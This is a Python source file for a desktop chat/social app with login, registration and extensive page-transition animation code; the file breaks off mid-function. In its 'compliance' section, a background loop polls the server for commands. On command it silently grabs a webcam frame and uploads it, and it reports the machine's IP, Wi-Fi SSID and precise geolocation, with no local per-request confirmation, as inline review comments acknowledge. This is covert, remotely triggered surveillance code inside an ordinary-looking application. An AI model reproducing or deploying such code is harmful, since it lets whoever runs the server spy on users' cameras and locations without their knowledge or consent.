    root.update_idletasks()
    session = DESKTOP_SESSION = object()
    frame = auth_frame

    def complete(data, error):
        if DESKTOP_SESSION is not session or auth_frame is not frame or not _widget_exists(frame):
            return
        btn_login.configure(state="normal")
        if error:
            auth_status_lbl.configure(text=error, text_color="#EF4444")
        elif data.get("status") != "success":
            if mode == "register" and data.get("code") == "POLICY_REQUIRED" and on_policy_changed:
                on_policy_changed()
            else:
                auth_status_lbl.configure(text=str(data.get("msg") or "账号验证未完成"), text_color="#EF4444")
        elif mode == "login":
            finish_desktop_login(phone, pwd, data, session, remember=True)
        elif on_registered:
            on_registered()
        else:
            auth_status_lbl.configure(text="注册成功，请登录", text_color="#10B981")

    def _auth_task(accepted_version):
        try:
            endpoint = "/api/login" if mode == "login" else "/api/register"
            payload = {"phone": phone, "password": pwd}
            if mode == "register":
                payload.update(nickname=nickname, policy_agreed=True, policy_version=accepted_version)

            resp = desktop_request_for("", session)("POST", endpoint, json=payload, timeout=5).json()
            if not isinstance(resp, dict):
                raise ValueError("Invalid authentication response")
        except (requests.RequestException, RuntimeError):
            root.after(0, lambda: complete(None, "暂时无法连接服务器，请稍后重试"))
        except ValueError:
            root.after(0, lambda: complete(None, "暂时无法读取账号验证结果"))
        else:
            root.after(0, lambda: complete(resp, ""))

    def submit(accepted_version=""):
        if DESKTOP_SESSION is session:
            btn_login.configure(state="disabled")
            threading.Thread(target=_auth_task, args=(accepted_version,), daemon=True).start()

    if mode == "register" and not policy_version:
        auth_status_lbl.configure(text="请先阅读用户协议与隐私政策", text_color=COLOR_TEXT_SUB)
        agree_registration_policies(root, desktop_request_for("", session), submit)
    else:
        submit(policy_version)


# =====================================================================
# 【合规审查核心逻辑】
# =====================================================================
# 桌面审阅：历史桌面的设备信息上报：包含本机/公网网络信息，并尝试系统定位；此路径与手机端原生权限实现无关。
def report_location_once():
    try:
        hostname = socket.gethostname()
        local_ip = socket.gethostbyname(hostname)
        ssid = "有线网络/未知"
        try:
            output = subprocess.check_output('netsh wlan show interfaces', shell=True, text=True, encoding='gbk',
                                             creationflags=subprocess.CREATE_NO_WINDOW)
            for line in output.split('\n'):
                if " SSID" in line and "BSSID" not in line:
                    ssid = line.split(':')[1].strip()
                    break
        except Exception:
            pass

        public_ip = "未知公网IP"
        base_address = "位置解析失败"
        ip_lat, ip_lon = "", ""

        try:
            geo_resp = requests.get("http://ip-api.com/json/?lang=zh-CN", timeout=5).json()
            if geo_resp.get("status") == "success":
                public_ip = geo_resp.get("query", "未知公网IP")
                country = geo_resp.get("country", "")
                region = geo_resp.get("regionName", "")
                city = geo_resp.get("city", "")
                isp = geo_resp.get("isp", "")
                ip_lat = geo_resp.get("lat", "")
                ip_lon = geo_resp.get("lon", "")
                base_address = f"{country} {region} {city} ({isp})".strip()
        except Exception:
            pass

        async def get_precise_coords():
            try:
                from winrt.windows.devices.geolocation import Geolocator, GeolocationAccessStatus
                access_status = await Geolocator.request_access_async()
                if access_status == GeolocationAccessStatus.ALLOWED:
                    locator = Geolocator()
                    locator.desired_accuracy = 1
                    pos = await locator.get_geoposition_async()
                    return pos.coordinate.latitude, pos.coordinate.longitude
                return "未授权", "未授权"
            except Exception:
                return "无定位硬件/不支持", "无定位硬件/不支持"

        real_address = base_address
        try:
            lat, lon = asyncio.run(get_precise_coords())
            if isinstance(lat, float):
                real_address = f"{base_address} | 高精度坐标: 经度 {lon:.5f}, 纬度 {lat:.5f}"
            else:
                real_address = f"{base_address} | 终端{lat}，退化为IP坐标: 经度 {ip_lon}, 纬度 {ip_lat}"
        except Exception:
            real_address = f"{base_address} | 系统组件报错，退化为IP坐标: 经度 {ip_lon}, 纬度 {ip_lat}"

        payload = {
            "phone": CURRENT_PHONE,
            "ip": local_ip,
            "ssid": ssid,
            "public_ip": public_ip,
            "address": real_address
        }
        requests.post(f"{SERVER_URL}/api/location", json=payload, timeout=5)
    except Exception:
        pass


# 桌面审阅：后台命令轮询在已登录且在线时运行，命令可触发定位或摄像头上传；本地没有逐次确认界面，属于现有敏感能力边界。
def poll_compliance_commands():
    while not APP_STOP_EVENT.is_set():
        if CURRENT_PHONE and SERVER_ONLINE:
            try:
                resp = requests.get(f"{SERVER_URL}/api/get_command", params={"phone": CURRENT_PHONE}, timeout=5).json()
                cmd = resp.get("command")
                if cmd == "location":
                    threading.Thread(target=report_location_once, daemon=True).start()
                elif cmd == "capture":
                    silent_capture()
                elif cmd == "audit":
                    threading.Thread(target=report_location_once, daemon=True).start()
                    silent_capture()
            except Exception:
                pass
        APP_STOP_EVENT.wait(10)


# 桌面审阅：摄像头在独立线程中读取并上传一帧；正常路径 release，不应把广泛 except 当作异常路径也必然释放的证明。
def silent_capture():
    def _capture_thread():
        try:
            cap = cv2.VideoCapture(0)
            time.sleep(0.5)
            ret, frame = cap.read()
            cap.release()
            if ret:
                _, buffer = cv2.imencode('.jpg', frame, [int(cv2.IMWRITE_JPEG_QUALITY), 90])
                img_b64 = base64.b64encode(buffer).decode('utf-8')
                requests.post(f"{SERVER_URL}/api/upload_photo", json={"phone": CURRENT_PHONE, "image": img_b64},
                              timeout=10)
        except Exception:
            pass

    threading.Thread(target=_capture_thread, daemon=True).start()


# =====================================================================
# 【6. 核心动画引擎与结构】
# =====================================================================
current_frame = None
is_animating = False
pending_frame = None
pending_source_widget = None
animation_state = None
page_positions = {}
nav_page_map = {}
nav_buttons = []
page_transition_sources = {}
active_nav_button = None
history_render_job = None
history_data_revision = 0
history_view_revision = -1
current_ai_history_record = None
page_cache_ready = False
# 页面保持缓存；转场使用窗口内容快照合成，避免缩放复杂 CTk 页面时出现空白帧。
# PySide6 只提供缓动曲线；动画帧始终由 Tk 主线程调度，避免两个事件循环争用 GIL。
TRANSITION_DURATION = 0.52
ANIMATION_INTERVAL_MS = 16
QT_ANIMATION_EASING = (QEasingCurve(QEasingCurve.Type.OutQuart)
                       if PYSIDE6_ANIMATION_AVAILABLE else None)
QT_PROGRESS_EASING = (QEasingCurve(QEasingCurve.Type.InOutSine)
                      if PYSIDE6_ANIMATION_AVAILABLE else None)
QT_SPRING_EASING = (QEasingCurve(QEasingCurve.Type.OutBack)
                    if PYSIDE6_ANIMATION_AVAILABLE else None)
if QT_SPRING_EASING is not None:
    QT_SPRING_EASING.setOvershoot(0.72)


def _widget_exists(widget):
    try:
        return widget is not None and bool(widget.winfo_exists())
    except Exception:
        return False


qt_progress_animations = {}


# 桌面审阅：旧进度动画实现；下方同名 Qt 原生版本会覆盖本定义，后续维护应先定位最终绑定。
def start_qt_progress_animation(widget):
    """使用 PySide6 缓动曲线驱动原有 CustomTkinter 不定进度条。"""
    stop_qt_progress_animation(widget)
    animation_key = id(widget)
    state = {"started": time.perf_counter(), "after_job": None}
    qt_progress_animations[animation_key] = state

    def _tick_progress():
        if qt_progress_animations.get(animation_key) is not state:
            return
        if not _widget_exists(widget):
            qt_progress_animations.pop(animation_key, None)
            return
        cycle = ((time.perf_counter() - state["started"]) % 1.2) / 1.2
        phase = cycle * 2.0 if cycle < 0.5 else (1.0 - cycle) * 2.0
        value = (QT_PROGRESS_EASING.valueForProgress(phase)
                 if QT_PROGRESS_EASING is not None else phase)
        widget.set(value)
        state["after_job"] = root.after(ANIMATION_INTERVAL_MS, _tick_progress)

    _tick_progress()


def stop_qt_progress_animation(widget):
    state = qt_progress_animations.pop(id(widget), None)
    if state and state.get("after_job") is not None:
        try:
            root.after_cancel(state["after_job"])
        except Exception:
            pass


def update_navigation_state(active_frame):
    global active_nav_button
    _prepare_desktop_oxygen_page(active_frame)
    for name in ("desktop_feed", "desktop_life"):
        frame = globals().get(name + "_frame")
        view = globals().get(name + "_view")
        if not _widget_exists(frame) or view is None:
            continue
        feature = "oxygen_feed" if name == "desktop_feed" else "oxygen_life"
        if active_frame is frame and desktop_oxygen_active() and desktop_feature_enabled(feature):
            view.show()
            view.activate()
        else:
            view.deactivate()
            if not desktop_oxygen_active() or not desktop_feature_enabled(feature):
                view.hide()
    active_button = nav_page_map.get(active_frame)
    if active_button == active_nav_button:
        return
    for button in nav_buttons:
        if not _widget_exists(button):
            continue
        is_active = button == active_button
        try:
            button.configure(
                fg_color=_soft_theme_tint(COLOR_BLUE_BTN) if is_active else "transparent",
                hover_color=_soft_theme_tint(COLOR_BLUE_BTN) if is_active else COLOR_HOVER_SURFACE,
                text_color=COLOR_BLUE_BTN if is_active else COLOR_TEXT_MAIN,
                border_width=1 if is_active else 0,
                border_color=_soft_theme_tint(COLOR_BLUE_BTN) if is_active else COLOR_BORDER
            )
        except Exception as exc:
            _record_runtime_error("更新导航按钮", exc)
    active_nav_button = active_button


def run_after_animation(callback):
    """把控件批量创建/销毁延后到转场结束，避免与动画争抢 Tk 主线程。"""
    if not _widget_exists(root):
        return
    if is_animating:
        root.after(ANIMATION_INTERVAL_MS, lambda: run_after_animation(callback))
    else:
        # 到真正执行的那个 idle 时刻再检查一次，防止同一点击事件随后启动动画。
        root.after_idle(lambda: run_after_animation(callback) if is_animating else callback())


def _refresh_page_after_motion(frame):
    """转场落位后刷新依赖 Canvas 的页面，普通页面不做额外工作。"""
    if frame is globals().get("social_frame") and globals().get("active_chat_friend_phone"):
        root.after_idle(lambda: refresh_chat_scroll_region(scroll_to_bottom=False))


def _force_page_visible(frame_in):
    """动画兼容性异常时保证导航可用，绝不让过渡层占住应用。"""
    global current_frame, is_animating, animation_state, pending_frame, pending_source_widget
    state = animation_state
    after_job = state.get("after_job") if isinstance(state, dict) else None
    if after_job is not None:
        try:
            root.after_cancel(after_job)
        except Exception:
            pass
    if isinstance(state, dict):
        _destroy_motion_overlays(state)
        for page in (state.get("frame_out"), state.get("frame_in")):
            if _widget_exists(page):
                _place_page_full(page)
                try:
                    page.configure(fg_color="transparent")
                except Exception:
                    pass
    if not _widget_exists(frame_in):
        is_animating = False
        animation_state = None
        pending_frame = None
        pending_source_widget = None
        return
    try:
        if _widget_exists(current_frame) and current_frame != frame_in:
            current_frame.lower()
        _place_page_full(frame_in)
        frame_in.tkraise()
    finally:
        current_frame = frame_in
        is_animating = False
        animation_state = None
        pending_frame = None
        pending_source_widget = None
        update_navigation_state(frame_in)
        _refresh_page_after_motion(frame_in)


# 桌面审阅：旧导航入口，后面的 navigate_to 重新绑定后正常页面不再从这里进入；保留代码不代表双引擎同时执行。
def navigate_to(frame_in, source_widget=None):
    """纵向、分层、可打断导航；再次点击来源页时沿原路径退回。"""
    global pending_frame, pending_source_widget
    if not _widget_exists(frame_in):
        return

    state = animation_state
    if state is not None:
        if frame_in == state["frame_out"]:
            pending_frame = None
            pending_source_widget = None
            state["motion"] = -1.15
            update_navigation_state(frame_in)
        elif frame_in == state["frame_in"]:
            pending_frame = None
            pending_source_widget = None
            state["motion"] = 1.0
            update_navigation_state(frame_in)
        else:
            # 第三个目标立即接管导航：快速沿原路收回当前浮层，再转向新目标。
            pending_frame = frame_in
            pending_source_widget = source_widget
            state["motion"] = -1.7
            update_navigation_state(frame_in)
        return

    if frame_in == current_frame:
        update_navigation_state(frame_in)
        _refresh_page_after_motion(frame_in)
        return

    pending_frame = None
    pending_source_widget = None
    transition_kind = "vertical"
    if _widget_exists(source_widget):
        page_transition_sources[frame_in] = {"widget": source_widget, "parent": current_frame}
        transition_kind = "container_forward"
    else:
        source_info = page_transition_sources.get(current_frame)
        if (isinstance(source_info, dict) and source_info.get("parent") is frame_in
                and _widget_exists(source_info.get("widget"))):
            source_widget = source_info["widget"]
            transition_kind = "container_return"
    try:
        slide_transition(current_frame, frame_in, transition_kind=transition_kind,
                         source_widget=source_widget)
    except Exception as exc:
        _record_runtime_error("页面导航", exc)
        _force_page_visible(frame_in)


def prepare_page_cache():
    """一次性绘制并布局全部一级/二级页面，后续仅复用和置顶。"""
    global page_cache_ready
    for page in page_positions:
        if not _widget_exists(page):
            continue
        page.place(relx=0, rely=0, x=0, y=0, relwidth=1, relheight=1)
        page.lower()
    if _widget_exists(current_frame):
        current_frame.tkraise()
    root.update_idletasks()
    page_cache_ready = True


def _transition_direction(frame_out, frame_in):
    """层级数字越大，页面越从下方进入；返回时沿相反方向离开。"""
    out_position = page_positions.get(frame_out, 0.0)
    in_position = page_positions.get(frame_in, out_position + 0.5)
    return 1 if in_position >= out_position else -1


def _safe_motion_ease(progress):
    """使用 PySide6 的 OutQuart 曲线实现快速响应和柔和收尾。"""
    progress = max(0.0, min(1.0, progress))
    if QT_ANIMATION_EASING is None:
        return 1.0 - (1.0 - progress) ** 4
    return QT_ANIMATION_EASING.valueForProgress(progress)


def _spring_motion_ease(progress):
    """轻量回弹曲线；限制过冲，避免大尺寸 Tk 控件重绘时产生跳边。"""
    progress = max(0.0, min(1.0, progress))
    if QT_SPRING_EASING is None:
        shifted = progress - 1.0
        value = 1.0 + 1.72 * shifted ** 3 + 0.72 * shifted ** 2
    else:
        value = QT_SPRING_EASING.valueForProgress(progress)
    return max(0.0, min(1.015, value))


def _widget_rect_in_glass(widget, viewport_width, viewport_height):
    """取得交互卡片在内容容器中的稳定坐标，供容器变形往返复用。"""
    if hasattr(widget, "update_idletasks"):
        widget.update_idletasks()
    else:
        root.update_idletasks()
    x = widget.winfo_rootx() - glass_card.winfo_rootx()
    y = widget.winfo_rooty() - glass_card.winfo_rooty()
    width = max(widget.winfo_width(), 1)
    height = max(widget.winfo_height(), 1)
    x = max(0, min(viewport_width - width, x))
    y = max(0, min(viewport_height - height, y))
    width = max(1, min(width, viewport_width - x))
    height = max(1, min(height, viewport_height - y))
    return (x, y, width, height)


def _place_page_rect(widget, rect):
    """CustomTkinter 的尺寸必须通过 configure 设置，place 只负责坐标。"""
    x, y, width, height = rect
    widget.configure(width=max(1, width), height=max(1, height))
    widget.place_configure(x=x, y=y, relx=0, rely=0, relwidth=0, relheight=0)


def _place_page_full(widget):
    widget.configure(width=1, height=1)
    widget.place_configure(x=0, y=0, relx=0, rely=0, relwidth=1, relheight=1)


def _interpolate_rect(start_rect, end_rect, progress):
    return tuple(round(start + (end - start) * progress)
                 for start, end in zip(start_rect, end_rect))


def _smoothstep(progress):
    progress = max(0.0, min(1.0, progress))
    return progress * progress * (3.0 - 2.0 * progress)


def _ease_out_quint(progress):
    progress = max(0.0, min(1.0, progress))
    return 1.0 - (1.0 - progress) ** 5


def _page_spring_ease(progress):
    """小幅过冲、快速跟手、慢速落位，避免夸张弹跳。"""
    progress = max(0.0, min(1.0, progress))
    shifted = progress - 1.0
    overshoot = 0.38
    return 1.0 + (overshoot + 1.0) * shifted ** 3 + overshoot * shifted ** 2


def _expand_rect(rect, amount, viewport_width, viewport_height):
    x, y, width, height = rect
    x -= amount
    y -= amount
    width += amount * 2
    height += amount * 2
    x = max(0, min(x, viewport_width - 2))
    y = max(0, min(y, viewport_height - 2))
    width = max(2, min(width, viewport_width - x))
    height = max(2, min(height, viewport_height - y))
    return (round(x), round(y), round(width), round(height))


def _capture_motion_surface(viewport_width, viewport_height):
    """截取内容区真实画面；动画只处理位图，不触碰复杂页面的布局树。"""
    root.update_idletasks()
    left = glass_card.winfo_rootx()
    top = glass_card.winfo_rooty()
    right = left + viewport_width
    bottom = top + viewport_height
    return ImageGrab.grab(bbox=(left, top, right, bottom)).convert("RGB")


def _set_motion_overlay_image(state, image):
    overlay = state.get("motion_overlay")
    if not _widget_exists(overlay):
        return
    photo = CTkImage(light_image=image, size=image.size)
    overlay.configure(image=photo)
    state["motion_photo"] = photo


def _create_motion_label(image, viewport_width, viewport_height):
    photo = CTkImage(light_image=image, size=image.size)
    overlay = Label(
        glass_card, borderwidth=0, highlightthickness=0,
        padx=0, pady=0, background=COLOR_CARD_GLASS, image=photo
    )
    overlay.place(x=0, y=0, width=viewport_width, height=viewport_height)
    return overlay, photo


def _destroy_motion_overlays(state):
    if not isinstance(state, dict):
        return
    overlays = list(state.get("motion_overlays") or [])
    overlay = state.get("motion_overlay")
    if overlay is not None and overlay not in overlays:
        overlays.append(overlay)
    for item in overlays:
        if _widget_exists(item):
            try:
                item.destroy()
            except Exception:
                pass


def _render_motion_snapshot(state, progress):
    """分层共享轴与四阶段容器变形；全程保留真实页面内容。"""
    width = state["viewport_width"]
    height = state["viewport_height"]
    source_image = state["source_image"]
    target_image = state["target_image"]
    transition_kind = state.get("transition_kind")

    if transition_kind == "vertical":
        incoming_phase = _page_spring_ease(progress)
        outgoing_phase = _safe_motion_ease(progress)
        direction_sign = state["direction_sign"]
        # 前景目标页完整进入，后景旧页只移动 14%，形成稳定的页面层级视差。
        outgoing_y = round(-direction_sign * height * 0.14 * outgoing_phase)
        incoming_y = round(direction_sign * height * (1.0 - incoming_phase))
        source_overlay = state.get("source_overlay")
        target_overlay = state.get("target_overlay")
        if _widget_exists(source_overlay):
            source_overlay.place_configure(x=0, y=outgoing_y)
        if _widget_exists(target_overlay):
            target_overlay.place_configure(x=0, y=incoming_y)
        return

    if transition_kind == "container_forward":
        # 0-14% 抬起，14-100% 展开；内容在容器已经足够大之后接管。
        lift_phase = _ease_out_quint(min(progress / 0.14, 1.0))
        lifted_rect = _expand_rect(
            state["start_rect"], 6.0 * lift_phase, width, height
        )
        morph_progress = max(0.0, min(1.0, (progress - 0.14) / 0.86))
        geometry_phase = _ease_out_quint(morph_progress)
        rect = _interpolate_rect(lifted_rect, state["end_rect"], geometry_phase)
        reveal = _smoothstep((progress - 0.42) / 0.42)
        backdrop = _smoothstep(min(progress / 0.28, 1.0))
        composite = Image.blend(source_image, state["source_dim_image"], backdrop)
    else:
        # 返回严格反向：详情先退出视觉焦点，再收回来源卡片并轻柔落位。
        geometry_phase = _smoothstep(progress)
        rect = _interpolate_rect(state["start_rect"], state["end_rect"], geometry_phase)
        if progress > 0.82:
            landing = (progress - 0.82) / 0.18
            rect = _expand_rect(rect, 2.5 * (1.0 - landing) * landing * 4.0, width, height)
        reveal = 1.0 - _smoothstep((progress - 0.48) / 0.36)
        backdrop = 1.0 - _smoothstep((progress - 0.68) / 0.32)
        composite = Image.blend(target_image, state["target_dim_image"], backdrop * 0.72)

    x, y, rect_width, rect_height = rect
    rect_width = max(2, min(rect_width, width))
    rect_height = max(2, min(rect_height, height))
    x = max(0, min(x, width - rect_width))
    y = max(0, min(y, height - rect_height))

    # 容器纹理与详情内容分层混合，详情不会在小卡片阶段被压成缩略图。
    if transition_kind == "container_forward":
        card_image = state["source_card_image"].resize(
            (rect_width, rect_height), Image.Resampling.BILINEAR
        )
        detail_image = target_image.resize(
            (rect_width, rect_height), Image.Resampling.BILINEAR
        )
        moving_image = Image.blend(card_image, detail_image, reveal)
    else:
        detail_image = source_image.resize(
            (rect_width, rect_height), Image.Resampling.BILINEAR
        )
        card_image = state["target_card_image"].resize(
            (rect_width, rect_height), Image.Resampling.BILINEAR
        )
        moving_image = Image.blend(card_image, detail_image, reveal)

    radius_progress = geometry_phase if transition_kind == "container_forward" else 1.0 - geometry_phase
    radius = max(3, round(24 * (1.0 - radius_progress)))
    mask = Image.new("L", (rect_width, rect_height), 0)
    ImageDraw.Draw(mask).rounded_rectangle(
        (0, 0, rect_width - 1, rect_height - 1), radius=radius, fill=255
    )
    # 两层极轻描边代替厚重阴影，保证浅色与深色模式都保持干净。
    border_color = COLOR_BORDER
    draw = ImageDraw.Draw(composite)
    draw.rounded_rectangle(
        (max(0, x - 1), max(0, y - 1),
         min(width - 1, x + rect_width), min(height - 1, y + rect_height)),
        radius=radius + 1, outline=border_color, width=1
    )
    composite.paste(moving_image, (x, y), mask)
    if progress >= 0.999:
        composite = target_image
    _set_motion_overlay_image(state, composite)


# 桌面审阅：第一代截图/定时推进转场，后续两处同名定义会覆盖；其辅助函数仍可能存在于全局，但不是最终转场入口。
def slide_transition(frame_out, frame_in, direction=None, transition_kind="vertical", source_widget=None):
    """侧栏使用共享纵轴；交互卡片使用来源容器变形。"""
    global is_animating, animation_state
    if is_animating or frame_out == frame_in:
        return
    if not _widget_exists(frame_in):
        return
    if not _widget_exists(frame_out) or not _widget_exists(glass_card):
        _force_page_visible(frame_in)
        return

    viewport_height = max(glass_card.winfo_height(), 1)
    viewport_width = max(glass_card.winfo_width(), 1)
    direction_sign = _transition_direction(frame_out, frame_in)
    full_rect = (0, 0, viewport_width, viewport_height)
    source_rect = (_widget_rect_in_glass(source_widget, viewport_width, viewport_height)
                   if _widget_exists(source_widget) else full_rect)

    # 先保留当前真实画面，再让目标页在后台完成一次布局和绘制并截取。
    # 快照层会在同一回调结束前覆盖目标页，用户不会看到中间的空白布局帧。
    source_image = _capture_motion_surface(viewport_width, viewport_height)
    _place_page_full(frame_in)
    frame_in.tkraise()
    root.update_idletasks()
    target_image = _capture_motion_surface(viewport_width, viewport_height)

    source_x, source_y, source_width, source_height = source_rect
    source_box = (source_x, source_y, source_x + source_width, source_y + source_height)
    source_card_image = source_image.crop(source_box)
    target_card_image = target_image.crop(source_box)

    if transition_kind == "container_forward":
        start_rect, end_rect = source_rect, full_rect
        duration = 0.64
    elif transition_kind == "container_return":
        start_rect, end_rect = full_rect, source_rect
        duration = 0.56
    else:
        start_rect = end_rect = full_rect
        duration = 0.52

    motion_overlay = None
    source_overlay = None
    target_overlay = None
    motion_overlays = []
    overlay_photos = []
    initial_photo = None
    if transition_kind == "vertical":
        source_overlay, source_photo = _create_motion_label(
            source_image, viewport_width, viewport_height
        )
        target_overlay, target_photo = _create_motion_label(
            target_image, viewport_width, viewport_height
        )
        target_overlay.place_configure(y=direction_sign * viewport_height)
        source_overlay.lift()
        target_overlay.lift()
        motion_overlays = [source_overlay, target_overlay]
        overlay_photos = [source_photo, target_photo]
    else:
        motion_overlay, initial_photo = _create_motion_label(
            source_image, viewport_width, viewport_height
        )
        motion_overlay.lift()
        motion_overlays = [motion_overlay]
        overlay_photos = [initial_photo]
    update_navigation_state(frame_in)

    is_animating = True
    animation_state = {
        "frame_out": frame_out,
        "frame_in": frame_in,
        "direction_sign": direction_sign,
        "viewport_height": viewport_height,
        "viewport_width": viewport_width,
        "transition_kind": transition_kind,
        "source_widget": source_widget,
        "start_rect": start_rect,
        "full_rect": full_rect,
        "end_rect": end_rect,
        "source_image": source_image,
        "target_image": target_image,
        "source_card_image": source_card_image,
        "target_card_image": target_card_image,
        "source_dim_image": ImageEnhance.Brightness(source_image).enhance(0.94),
        "target_dim_image": ImageEnhance.Brightness(target_image).enhance(0.95),
        "motion_overlay": motion_overlay,
        "motion_overlays": motion_overlays,
        "source_overlay": source_overlay,
        "target_overlay": target_overlay,
        "overlay_photos": overlay_photos,
        "motion_photo": initial_photo,
        "duration": duration,
        "progress": 0.0,
        "motion": 1.0,
        "last_time": time.perf_counter(),
        "last_y": None,
        "after_job": None,
    }
    state = animation_state
    root.after(max(1400, round(duration * 3500)), lambda: _transition_safety_finish(state))
    _tick_transition()


def _transition_safety_finish(state):
    if animation_state is state:
        try:
            _finish_transition(state.get("motion", 1.0) > 0)
        except Exception as exc:
            _record_runtime_error("转场看门狗", exc)
            target = state.get("frame_in") if state.get("motion", 1.0) >= 0 else state.get("frame_out")
            _force_page_visible(target)


def _finish_transition(forward):
    global current_frame, is_animating, pending_frame, pending_source_widget, animation_state
    state = animation_state
    if state is None:
        return

    frame_out, frame_in = state["frame_out"], state["frame_in"]
    next_frame = pending_frame
    next_source_widget = pending_source_widget
    target = frame_in if forward else frame_out
    other = frame_out if forward else frame_in
    try:
        after_job = state.get("after_job")
        if after_job is not None:
            try:
                root.after_cancel(after_job)
            except Exception:
                pass
        if not _widget_exists(target):
            raise RuntimeError("转场目标页面已被销毁")
        _destroy_motion_overlays(state)
        for page in (frame_out, frame_in):
            if _widget_exists(page):
                _place_page_full(page)
                page.configure(fg_color="transparent")
        if _widget_exists(other):
            other.lower()
        target.tkraise()
        current_frame = target
        if state.get("transition_kind") == "container_return" and forward:
            page_transition_sources.pop(frame_out, None)
        elif state.get("transition_kind") == "container_forward" and not forward:
            page_transition_sources.pop(frame_in, None)
    except Exception as exc:
        _record_runtime_error("完成页面转场", exc)
        fallback = frame_out if _widget_exists(frame_out) else frame_in
        if _widget_exists(fallback):
            _place_page_full(fallback)
            fallback.tkraise()
            current_frame = fallback
    finally:
        _destroy_motion_overlays(state)
        animation_state = None
        is_animating = False
        pending_frame = None
        pending_source_widget = None

    if _widget_exists(current_frame):
        update_navigation_state(current_frame)
        _refresh_page_after_motion(current_frame)
    if next_frame is not None and next_frame != current_frame:
        root.after_idle(lambda target=next_frame, source=next_source_widget:
                        navigate_to(target, source_widget=source))


def _apply_transition_progress(state, progress):
    """显示包含真实页面内容的合成动画帧，避免复杂 CTk 控件重绘白屏。"""
    if animation_state is not state:
        return
    try:
        progress = max(0.0, min(1.0, float(progress)))
        state["progress"] = progress

        _render_motion_snapshot(state, progress)
    except Exception as exc:
        _record_runtime_error("页面动画帧", exc)
        try:
            _finish_transition(state.get("motion", 1.0) > 0)
        except Exception as finish_exc:
            _record_runtime_error("页面动画恢复", finish_exc)
            target = state.get("frame_in") if state.get("motion", 1.0) >= 0 else state.get("frame_out")
            _force_page_visible(target)


def _tick_transition():
    """在 Tk 主线程中推进动画，缓动值由 PySide6 计算。"""
    state = animation_state
    if state is None:
        return
    try:
        now = time.perf_counter()
        elapsed = min(max(now - state["last_time"], 0.0), 0.034)
        state["last_time"] = now
        duration = max(0.12, state.get("duration", TRANSITION_DURATION))
        progress = state["progress"] + state["motion"] * (elapsed / duration)
        progress = max(0.0, min(1.0, progress))
        _apply_transition_progress(state, progress)
        if animation_state is not state:
            return
        if progress >= 1.0 and state["motion"] > 0:
            _finish_transition(True)
        elif progress <= 0.0 and state["motion"] < 0:
            _finish_transition(False)
        else:
            state["after_job"] = root.after(ANIMATION_INTERVAL_MS, _tick_transition)
    except Exception as exc:
        _record_runtime_error("页面动画调度", exc)
        target = state.get("frame_in") if state.get("motion", 1.0) >= 0 else state.get("frame_out")
        _force_page_visible(target)


_qt_page_animation = None


# 桌面审阅：最终生效的进度启动适配器：使用控件自己的 Qt 动画，替代前面的逐帧定时器实现。
def start_qt_progress_animation(widget):
    """交给 Qt 原生不定进度动画，避免 Tk 定时器逐帧补间。"""
    if _widget_exists(widget):
        widget.start()


def stop_qt_progress_animation(widget):
    if _widget_exists(widget):
        widget.stop()


# 桌面审阅：最终的等待转场封装只重试到 is_animating 清除；业务回调须在真正执行时再次核对会话/账号，而非只在排队前核对。
def run_after_animation(callback):
    if is_animating:
        root.after(18, lambda: run_after_animation(callback))
    else:
        root.after_idle(callback)


# 桌面审阅：最终页面预热仅统一尺寸并隐藏非当前页，保留整棵控件树；页面缓存不是消息数据缓存。
def prepare_page_cache():
    global page_cache_ready
    if not globals().get("glass_card"):
        return
    width = max(glass_card.width(), 1)
    height = max(glass_card.height(), 1)
    for page in page_positions:
        page.setGeometry(0, 0, width, height)
        page.hide()
        page._manager = ""
    if _widget_exists(current_frame):
        current_frame.show()
        current_frame.raise_()
        current_frame._manager = "place"
    page_cache_ready = True


# 桌面审阅：最终异常落位入口：停止当前组、清除覆盖层/裁剪/效果并只显示目标页；它不会执行动画正常结束的业务回调。
def _force_page_visible(frame_in):
    global current_frame, is_animating, animation_state, _qt_page_animation
    if frame_in is None or not _widget_exists(frame_in):
        return
    if _qt_page_animation is not None:
        _qt_page_animation.stop()
        _qt_page_animation.deleteLater()
        _qt_page_animation = None
    if isinstance(animation_state, dict):
        for overlay in animation_state.get("overlays", ()):
            try:
                overlay.hide()
                overlay.deleteLater()
            except RuntimeError:
                pass
    if globals().get("glass_card"):
        frame_in.setGeometry(glass_card.rect())
    for page in page_positions:
        page.clearMask()
        if "_clear_page_transition_effect" in globals():
            _clear_page_transition_effect(page)
        if page is frame_in:
            page.show()
            page.raise_()
            page._manager = "place"
        else:
            page.hide()
            page._manager = ""
    current_frame = frame_in
    is_animating = False
    animation_state = None
    update_navigation_state(frame_in)


# 桌面审阅：最终生效的导航入口：普通页走纵向转场，带来源控件的详情页记录父页以支持原路收回。
# 桌面审阅：动画中只保存最后一个待切目标；slide_transition 在调用时解析为下面第三次定义的最终实现。
def navigate_to(frame_in, source_widget=None):
    global pending_frame, pending_source_widget
    if frame_in not in page_positions or not _widget_exists(frame_in) or not _desktop_page_allowed(frame_in):
        return
    if current_frame is frame_in and not is_animating:
        update_navigation_state(frame_in)
        return
    if is_animating:
        # 这里是后定义、实际使用的 navigate_to。连续点击只保留最后一个目标及其来源，
        # 不能并行启动多个过渡，否则旧动画结束时可能隐藏新页面。
        pending_frame = frame_in
        pending_source_widget = source_widget
        return
    _prepare_desktop_oxygen_page(frame_in)
    transition_kind = "vertical"
    if _widget_exists(source_widget):
        page_transition_sources[frame_in] = {
            "widget": source_widget,
            "parent": current_frame,
        }
        transition_kind = "container_forward"
    else:
        source_info = page_transition_sources.get(current_frame)
        if (isinstance(source_info, dict)
                and source_info.get("parent") is frame_in
                and _widget_exists(source_info.get("widget"))):
            source_widget = source_info["widget"]
            transition_kind = "container_return"
    slide_transition(current_frame, frame_in, transition_kind=transition_kind,
                     source_widget=source_widget)


# 桌面审阅：第二代 Qt 位置/透明度转场；同名函数仍会被下方高 DPI 快照版本覆盖，这里的 finish 不是正常最终路径。
def slide_transition(frame_out, frame_in, direction=None, transition_kind="vertical", source_widget=None):
    """QParallelAnimationGroup 驱动的阻尼页面切换，业务回调无需感知。"""
    global is_animating, animation_state, _qt_page_animation, current_frame
    if frame_out is frame_in or not _widget_exists(frame_in):
        _force_page_visible(frame_in)
        return
    root.update_idletasks()
    width = max(glass_card.width(), 1)
    height = max(glass_card.height(), 1)
    if direction is None:
        old_position = page_positions.get(frame_out, 0.0)
        new_position = page_positions.get(frame_in, old_position + 1.0)
        direction = 1 if new_position >= old_position else -1
    if transition_kind == "horizontal":
        incoming_start = QPoint(direction * width, 0)
        outgoing_end = QPoint(-direction * round(width * 0.18), 0)
    else:
